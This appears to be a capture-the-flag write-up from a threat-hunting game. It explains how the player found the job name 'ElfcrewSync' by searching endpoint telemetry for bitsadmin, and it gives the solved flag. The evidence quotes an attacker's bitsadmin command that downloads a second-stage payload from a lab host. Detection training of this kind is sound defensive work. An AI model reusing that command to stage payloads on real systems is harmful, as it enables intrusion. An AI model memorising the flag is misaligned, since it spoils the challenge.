## Door 7: ? | Chapter 2: For Sale | 20 points

## Door 7: For Sale | Chapter 2: ? | 20 points

- **Question:** What did the attacker name the background transfer that delivered the second stage? (job name)
- **Status:** Solved
- **Time:** 07:13-07:22 (9 min)
- **Flag:** ElfcrewSync

### What worked

I used Explorer with Data source / processor set to All (Last 30 days) and narrowed it down with `endpointHostName:DESKTOP-S0LRJ3V AND "bitsadmin"`, which returned only one result.

![Explorer query](../screenshots/c2-d07-query.png)

### Key evidence

- **Logged:** 2026-11-04 13:41:14 Danish time
- **Host:** DESKTOP-S0LRJ3V
- **User (`logonUser`):** Administrator
- **Event type:** TELEMETRY_PROCESS_CREATE
- **Program (`objectFilePath`):** `C:\Windows\System32\bitsadmin.exe`
- **Command (`objectCmd`):** `"bitsadmin.exe" /transfer ElfcrewSync /download /priority FOREGROUND https://temper/api/lab-sink/probe?variant=stage2 C:\ProgramData\TmLab\elfcrew_stage2.dat`
- **Started by (`processFilePath`):** `C:\Program Files\TemperAgent\temper-agent.exe` (the game's replay agent)

![Job name in objectCmd](../screenshots/c2-d07-answer.png)

### Dead ends

I tried to use `Start-BitsTransfer` at the beginning, but the search queries returned nothing.

### Lesson learned
